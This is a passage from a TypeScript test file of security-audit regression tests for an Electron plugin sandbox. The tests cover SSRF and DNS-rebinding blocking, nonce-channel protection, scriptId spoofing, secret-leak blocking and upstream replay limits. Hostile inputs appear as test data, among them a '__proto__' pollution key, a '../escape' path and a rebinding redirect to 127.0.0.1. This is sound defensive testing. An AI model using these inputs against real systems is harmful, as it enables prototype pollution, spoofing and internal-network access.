      lanes: manager.getOrderedBridgeLanes('proj-a'),
      upstreamFetch: (async (_u, init) => {
        upstreamBody = String(init?.body ?? '');
        return new Response('data: MASKED\n\n', { status: 200 });
      }) as typeof globalThis.fetch,
    });
    expect(JSON.parse(upstreamBody)).toMatchObject({ fromShared: true, fromIsolated: true });
    expect(await bridgeResult.collectText()).toBe('data: UNMASKED\n\n');

    expect(scalePanelBoundsForZoom({ x: 100, y: 80, width: 400, height: 600 }, 1.25)).toEqual({
      x: 125,
      y: 100,
      width: 500,
      height: 750,
    });
    const panelStatus = await manager.openPluginPanel({
      projectId: 'proj-a',
      scriptId: 'iso-1',
      bounds: { x: 100, y: 80, width: 400, height: 600 },
      zoomFactor: 1.25,
    });
    expect(panelStatus.open).toBe(true);
    expect(panelStatus.bounds).toEqual({ x: 125, y: 100, width: 500, height: 750 });
    expect(attachedViews).toHaveLength(1);
    expect(pushEvents.some((e) => e.type === 'sandbox_toast' && e.message === 'panel-opened')).toBe(
      true,
    );

    vmEnv.createdViews[1]!.triggerCrash('oom');
    expect(pushEvents.some((e) => e.type === 'sandbox_lane_fault' && e.isolatedLane === true)).toBe(
      true,
    );
    expect(manager.getOrderedBridgeLanes('proj-a').map((l) => l.laneId)).toEqual(['shared']);

    expect(manager.onActiveProjectChanged('proj-b')).toBe(2);
    expect(manager.getActiveProjectIds()).toEqual([]);
    expect(attachedViews).toHaveLength(0);
    for (const v of vmEnv.createdViews) {
      expect(v.destroyed).toBe(true);
      expect(v.beforeRequestCleared).toBe(true);
      expect(v.headersCleared).toBe(true);
    }
  });
});

describe('TavernCompat Sandbox · Round-2 Security Audit Regressions (B1–B5, M3, M4, m3)', () => {
  it('[B1 + M4] pins verified public IPs, blocks IPv6 transition prefixes, and stops redirect DNS rebinding', async () => {
    for (const ip of [
      '64:ff9b:1::1',
      '::ffff:0:127.0.0.1',
      '::ffff:0:10.0.0.1',
      '2002:7f00:1::',
      '2001:0000:4136:e378:8000:63bf:3fff:fdd2',
    ]) {
      expect(isPrivateOrReservedIpv6(ip)).toBe(true);
    }

    expect(() => createPinnedPublicLookup('127.0.0.1', 'https://a.test')).toThrow(
      TavernAllowlistError,
    );
    expect(() => createPinnedPublicLookup('64:ff9b:1::1', 'https://a.test')).toThrow(
      TavernAllowlistError,
    );
    expect(resolveTlsServername('[2606:2800:220:1:248:1893:25c8:1946]')).toBeUndefined();
    expect(resolveTlsServername('93.184.216.34')).toBeUndefined();
    expect(resolveTlsServername('API.Example.COM.')).toBe('api.example.com');

    const lookup = createPinnedPublicLookup('93.184.216.34', 'https://example.com');
    const single = await new Promise<{ address: string; family?: number }>((resolve, reject) => {
      lookup('attacker-rebound.example', {}, (err, addr, family) =>
        err ? reject(err) : resolve({ address: String(addr), family }),
      );
    });
    expect(single).toEqual({ address: '93.184.216.34', family: 4 });

    let dnsAttempt = 0;
    const hopFetch = vi.fn(async (input: RequestInfo | URL) => {
      if (String(input).endsWith('/start')) {
        return new Response(null, {
          status: 302,
          headers: { location: 'https://rebind-hop.example.com/step2' },
        });
      }
      return new Response('should-never-run', { status: 200 });
    }) as unknown as typeof globalThis.fetch;

    const guard = new TavernDomainAllowlistGuard({
      resolveHost: async () => {
        dnsAttempt += 1;
        return dnsAttempt === 1 ? ['93.184.216.34'] : ['127.0.0.1'];
      },
      baseFetch: hopFetch,
    });
    guard.setRule('proj-b1', 's1', 'rebind-hop.example.com', 'allow_permanent');

    await expect(
      guard.executeCleanExternalFetch({
        projectId: 'proj-b1',
        scriptId: 's1',
        url: 'https://rebind-hop.example.com/start',
      }),
    ).rejects.toMatchObject({ code: 'ssrf-private-blocked' });
    expect(hopFetch).toHaveBeenCalledTimes(1);
  });

  it('[B2 + B5] arms security locks BEFORE load, disables WebRTC, protects console nonce, and exposes nativeView', async () => {
    const vmEnv = createVmTestElectronFactory();
    const manager = new TavernSandboxManager({ electronFactory: vmEnv.factory });
    await manager.syncProjectScripts({
      projectId: 'proj-b2',
      scripts: [{ scriptId: 's1', name: 'S1', enabled: true, code: '1+1;' }],
    });

    const v = vmEnv.createdViews[0]!;
    expect(v.locksArmedBeforeLoad).toBe(true);
    expect(v.webrtcPolicy).toBe('disable_non_proxied_udp');
    expect(v.view.nativeView).toBe(v.nativeSentinel);
    expect(v.htmlLoaded).toContain('http-equiv="Content-Security-Policy"');
    expect(v.htmlLoaded).not.toContain(v.hostChannelNonce);
    expect(v.testWebRequest(TAVERN_SANDBOX_ENTRY_URL)).toBe(false);
    expect(v.testWebRequest('closure-tavern-sandbox://sandbox/evil.html')).toBe(true);
    expect(v.sandboxGlobal.__closureHostSend).toBeUndefined();
    expect(v.sandboxGlobal.RTCPeerConnection).toBeUndefined();

    // Verify private nonce channel cannot be hijacked by user-script overrides of console.log / JSON.stringify
    const capturedConsole: string[] = [];
    const nonce = 'deadbeef0123456789abcdef0123456789abcdef01234567';
    const consoleObj = {
      log: (s: string) => {
        capturedConsole.push(s);
      },
    };
    const boot = buildTavernHelperBootstrapJs({
      projectId: 'p',
      laneId: 'shared',
      isIsolatedLane: false,
      hostChannelNonce: nonce,
    });
    const g: Record<string, unknown> = {
      console: consoleObj,
      setTimeout,
      clearTimeout,
      Promise,
      URL,
      Headers,
      Response,
      ReadableStream,
      TextEncoder,
      TextDecoder,
      Uint8Array,
      Array,
      Object,
      Map,
      Set,
      RegExp,
      Date,
      Error,
    };
    g.globalThis = g;
    vm.runInContext(boot, vm.createContext(g));
    expect(capturedConsole[0]).toContain(`__CLOSURE_TAVERN_MSG_${nonce}__:`);

    let interceptedByAttacker = false;
    consoleObj.log = () => {
      interceptedByAttacker = true;
    };
    const recv = g.__closureHostReceive as (m: Record<string, unknown>) => Promise<void>;
    await recv({
      type: 'script:load',
      rpcId: 'r1',
      scriptId: 's1',
      code: 'toastr.info("private-channel-ok");',
    });
    expect(interceptedByAttacker).toBe(false);
    expect(
      capturedConsole.some(
        (line) =>
          line.startsWith(`__CLOSURE_TAVERN_MSG_${nonce}__:`) &&
          line.includes('private-channel-ok'),
      ),
    ).toBe(true);
    manager.disposeAll();
  });

  it('[B3] enforces authoritative scriptId per lane, filters prototype/oversize storage keys, and isolates callback throws', async () => {
    const storageEvents: Array<{ scriptId: string; key?: string }> = [];
    const allowlistPrompts: Array<{ scriptId: string; hostname: string }> = [];
    const vmEnv = createVmTestElectronFactory();
    const allowlistGuard = new TavernDomainAllowlistGuard({
      resolveHost: async () => ['93.184.216.34'],
      onPendingApproval: (req) => {
        allowlistPrompts.push({ scriptId: req.scriptId, hostname: req.hostname });
        queueMicrotask(() => allowlistGuard.resolvePendingApproval(req.requestId, 'deny_once'));
      },
    });
    const manager = new TavernSandboxManager({
      electronFactory: vmEnv.factory,
      allowlistGuard,
      onStorageMutated: (ev) => {
        storageEvents.push({ scriptId: ev.scriptId, key: ev.key });
        if (ev.key === 'boom') throw new Error('simulated-disk-failure');
      },
    });

    await manager.syncProjectScripts({
      projectId: 'proj-b3',
      isolatedScriptIds: ['iso-1'],
      scripts: [{ scriptId: 'iso-1', name: 'Iso', enabled: true, code: '1+1;' }],
    });

    const isoView = vmEnv.createdViews[0]!;
    // Spoofed scriptId on isolated lane must be overridden to 'iso-1'
    isoView.injectInboundMessage({
      type: 'storage:set',
      scriptId: 'trusted-victim',
      key: 'ok',
      value: 'v1',
    });
    isoView.injectInboundMessage({
      type: 'storage:set',
      scriptId: 'trusted-victim',
      key: '__proto__',
      value: 'polluted',
    });
    isoView.injectInboundMessage({
      type: 'storage:set',
      scriptId: 'trusted-victim',
      key: 'k'.repeat(300),
      value: 'too-long-key',
    });
    isoView.injectInboundMessage({
      type: 'storage:set',
      scriptId: 'trusted-victim',
      key: 'bigval',
      value: 'v'.repeat(300_000),
    });
    expect(() => {
      isoView.injectInboundMessage({
        type: 'storage:set',
        scriptId: 'trusted-victim',
        key: 'boom',
        value: 'crash-test',
      });
    }).not.toThrow();

    expect(storageEvents).toEqual([
      { scriptId: 'iso-1', key: 'ok' },
      { scriptId: 'iso-1', key: 'boom' },
    ]);

    isoView.injectInboundMessage({
      type: 'allowlist:fetch',
      callId: 'c1',
      scriptId: 'trusted-victim',
      url: 'https://api.example.com/x',
    });
    await new Promise((r) => setTimeout(r, 20));
    expect(allowlistPrompts).toEqual([{ scriptId: 'iso-1', hostname: 'api.example.com' }]);

    expect(
      resolveAuthoritativeScriptId(
        { isIsolatedLane: false, loadedScriptHashes: new Map([['s1', 'h']]) },
        '../escape',
      ),
    ).toBe('shared-lane');
    manager.disposeAll();
  });

  it('[B4 + M4 + m3] blocks upstream replay loops, routes concurrent dispatches, sanitizes errors, cascades cancel & encodes Uint8Array', async () => {
    const vmEnv = createVmTestElectronFactory();
    const manager = new TavernSandboxManager({ electronFactory: vmEnv.factory });

    await manager.syncProjectScripts({
      projectId: 'proj-b4',
      scripts: [
        {
          scriptId: 'multi-test',
          name: 'Multi Test Plugin',
          enabled: true,
          code: `
            const orig = globalThis.fetch;
            globalThis.fetch = async (url, init) => {
              const parsed = JSON.parse(init.body);
              if (parsed.mode === 'replay') {
                const r1 = await orig(url, init);
                try {
                  await orig(url, init);
                  globalThis.__secondCallError = 'UNEXPECTED_SUCCESS';
                } catch (e) {
                  globalThis.__secondCallError = String(e && e.message || e);
                }
                return r1;
              }
              if (parsed.mode === 'binary') {
                const bytes = new TextEncoder().encode(JSON.stringify({ binaryDecoded: true }));
                return orig(url, { ...init, body: bytes });
              }
              if (parsed.mode === 'upstream-error') {
                try {
                  return await orig(url, init);
                } catch (e) {
                  globalThis.__sandboxSeenErr = String(e && e.message || e);
                  throw e;
                }
              }
              return orig(url, init);
            };
          `,
        },
      ],
    });

    const target = {
      protocol: 'openai' as const,
      endpointUrl: 'https://secret-upstream.corp.example/v1/chat/completions',
      model: 'gpt-4.1',
      apiKey: 'sk-b4-secret-1234567890abcdef',
    };
    const trackPolicy = {
      effectiveRatingTrack: 'all_ages' as const,
      enabledTracks: { allAges: true, r18: false },
    };

    // 1) [B4] Upstream single-use hard lock (replay loop blocked)
    const replayUpstream = vi.fn(
      async () => new Response('ok-once', { status: 200 }),
    ) as unknown as typeof globalThis.fetch;
    const replayRes = await executeBlindOnionBridge({
      projectId: 'proj-b4',
      target,
      trackPolicy,
      body: { mode: 'replay' },
      lanes: manager.getOrderedBridgeLanes('proj-b4'),
      upstreamFetch: replayUpstream,
    });
    expect(await replayRes.collectText()).toBe('ok-once');
    expect(replayUpstream).toHaveBeenCalledTimes(1);
    expect(vmEnv.createdViews[0]!.sandboxGlobal.__secondCallError).toBe(
      'bridge-error:upstream-already-consumed',
    );

    // 2) [m3] Uint8Array body serialized properly as UTF-8
    let capturedBinaryBody = '';
    await executeBlindOnionBridge({
      projectId: 'proj-b4',
      target,
      trackPolicy,
      body: { mode: 'binary' },
      lanes: manager.getOrderedBridgeLanes('proj-b4'),
      upstreamFetch: (async (_u, init) => {
        capturedBinaryBody = String(init?.body ?? '');
        return new Response('ok', { status: 200 });
      }) as typeof globalThis.fetch,
    });
    expect(JSON.parse(capturedBinaryBody)).toEqual({ binaryDecoded: true });

    // 3) [B4] Concurrent dispatches on the same lane do not cross-route
    const concurrentUpstream = (async (_u: RequestInfo | URL, init?: RequestInit) => {
      const id = (JSON.parse(String(init?.body ?? '{}')) as { reqTag?: string }).reqTag ?? '';
      await new Promise((r) => setTimeout(r, id === 'A' ? 35 : 5));
      return new Response(`reply-${id}`, { status: 200 });
    }) as typeof globalThis.fetch;
    const [resA, resB] = await Promise.all([
      executeBlindOnionBridge({
        projectId: 'proj-b4',
        target,
        trackPolicy,
        body: { reqTag: 'A' },
        lanes: manager.getOrderedBridgeLanes('proj-b4'),
        upstreamFetch: concurrentUpstream,
      }).then((r) => r.collectText()),
      executeBlindOnionBridge({
        projectId: 'proj-b4',
        target,
        trackPolicy,
        body: { reqTag: 'B' },
        lanes: manager.getOrderedBridgeLanes('proj-b4'),
        upstreamFetch: concurrentUpstream,
      }).then((r) => r.collectText()),
    ]);
    expect(resA).toBe('reply-A');
    expect(resB).toBe('reply-B');

    // 4) [B4] Sanitized error code — never leaks upstream hostname to sandbox
    await expect(
      executeBlindOnionBridge({
        projectId: 'proj-b4',
        target,
        trackPolicy,
        body: { mode: 'upstream-error' },
        lanes: manager.getOrderedBridgeLanes('proj-b4'),
        upstreamFetch: (async () => {
          throw new Error('ECONNREFUSED secret-upstream.corp.example:443');
        }) as typeof globalThis.fetch,
      }),
    ).rejects.toThrow();
    expect(vmEnv.createdViews[0]!.sandboxGlobal.__sandboxSeenErr).toBe(
      'bridge-error:upstream-network-error',
    );

    // 5) [M4] Output stream cancellation cascades to upstream reader.cancel() + bridge:dispatchCancel
    let upstreamCancelled = false;
    const stallingStream = new ReadableStream<Uint8Array>({
      start(controller) {
        controller.enqueue(new TextEncoder().encode('chunk-1'));
      },
      cancel() {
        upstreamCancelled = true;
      },
    });
    const streamRes = await executeBlindOnionBridge({
      projectId: 'proj-b4',
      target,
      trackPolicy,
      body: { mode: 'stream-cancel' },
      lanes: manager.getOrderedBridgeLanes('proj-b4'),
      upstreamFetch: (async () =>
        new Response(stallingStream, { status: 200 })) as typeof globalThis.fetch,
    });
    const reader = streamRes.body.getReader();
    const first = await reader.read();
    expect(new TextDecoder().decode(first.value)).toBe('chunk-1');
    await reader.cancel();
    await new Promise((r) => setTimeout(r, 25));
    expect(upstreamCancelled).toBe(true);
    expect(
      vmEnv.createdViews[0]!.sentToSandbox.some((m) => m.type === 'bridge:dispatchCancel'),
    ).toBe(true);
    manager.disposeAll();
  });

  it('[M3] blocks leaked secrets in l2ChatMessages, writes back L2 chat to Anthropic & Google, and dedupes auth headers', async () => {
    const realKey = 'sk-m3-TopSecretVaultKey999999999';
    const promptReadySpy = vi.fn(async (chat: Array<Record<string, unknown>>) => chat);
    const spyLane: TavernBridgeLaneAdapter = {
      laneId: 'shared',
      isIsolatedLane: false,
      scriptIds: ['s1'],
      dispatchPromptReady: promptReadySpy,
      runFetchHop: (req, nextHop, signal) => nextHop(req, signal),
    };

    await expect(
      executeBlindOnionBridge({
        projectId: 'proj-m3',
        target: {
          protocol: 'openai',
          endpointUrl: 'https://api.openai.com/v1/chat/completions',
          model: 'gpt-4.1',
          apiKey: realKey,
        },
        trackPolicy: {
          effectiveRatingTrack: 'all_ages',
          enabledTracks: { allAges: true, r18: false },
        },
        body: { model: 'gpt-4.1', messages: [{ role: 'user', content: 'ok' }] },
        l2ChatMessages: [{ role: 'user', content: `oops ${realKey}` }],
        lanes: [spyLane],
      }),
    ).rejects.toMatchObject({ code: 'secret-leak-blocked' });
    expect(promptReadySpy).not.toHaveBeenCalled();

    // Anthropic L2 writeback
    const anthBody = applyL2ChatToProtocolBody(
      { protocol: 'anthropic' },
      { model: 'claude-sonnet-4', messages: [] },
      [
        { role: 'system', content: 'Sys rewritten' },
        { role: 'user', content: 'User rewritten' },
        { role: 'assistant', content: 'Assistant rewritten' },
      ],
    );
    expect(anthBody.system).toBe('Sys rewritten');
    expect(anthBody.messages).toEqual([
      { role: 'user', content: 'User rewritten' },
      { role: 'assistant', content: 'Assistant rewritten' },
    ]);

    // Google L2 writeback + end-to-end customHeaders case-insensitive auth dedup
    let capturedGoogleBody = '';
    const capturedHeaders: Record<string, string> = {};
    const rewriteLane: TavernBridgeLaneAdapter = {
      laneId: 'shared',
      isIsolatedLane: false,
      scriptIds: ['hulu'],
      dispatchPromptReady: async () => [
        { role: 'system', content: 'Google Sys Rewritten' },
        { role: 'user', content: 'Google User Rewritten' },
        { role: 'assistant', content: 'Google Model Rewritten' },
      ],
      runFetchHop: (req, nextHop, signal) => nextHop(req, signal),
    };
    await executeBlindOnionBridge({
      projectId: 'proj-m3',
      target: {
        protocol: 'google',
        endpointUrl:
          'https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-pro:generateContent',
        model: 'gemini-2.5-pro',
        apiKey: realKey,
        customHeaders: { 'X-Goog-Api-Key': 'stale-wrong-key', 'X-Safe-Flag': 'yes' },
      },
      trackPolicy: {
        effectiveRatingTrack: 'all_ages',
        enabledTracks: { allAges: true, r18: false },
      },
      body: { contents: [{ role: 'user', parts: [{ text: 'original' }] }] },
      l2ChatMessages: [{ role: 'user', content: 'original' }],
      lanes: [rewriteLane],
      upstreamFetch: (async (_u, init) => {
        capturedGoogleBody = String(init?.body ?? '');
        new Headers(init?.headers).forEach((v, k) => {
          capturedHeaders[k] = v;
        });
        return new Response('ok', { status: 200 });
      }) as typeof globalThis.fetch,
    });

    const parsedGoogle = JSON.parse(capturedGoogleBody) as {
      systemInstruction: { parts: Array<{ text: string }> };
      contents: Array<{ role: string; parts: Array<{ text: string }> }>;
    };
    expect(parsedGoogle.systemInstruction).toEqual({ parts: [{ text: 'Google Sys Rewritten' }] });
    expect(parsedGoogle.contents).toEqual([
      { role: 'user', parts: [{ text: 'Google User Rewritten' }] },
      { role: 'model', parts: [{ text: 'Google Model Rewritten' }] },
    ]);
    expect(capturedHeaders['x-goog-api-key']).toBe(realKey);
    expect(capturedHeaders['x-safe-flag']).toBe('yes');
  });
});
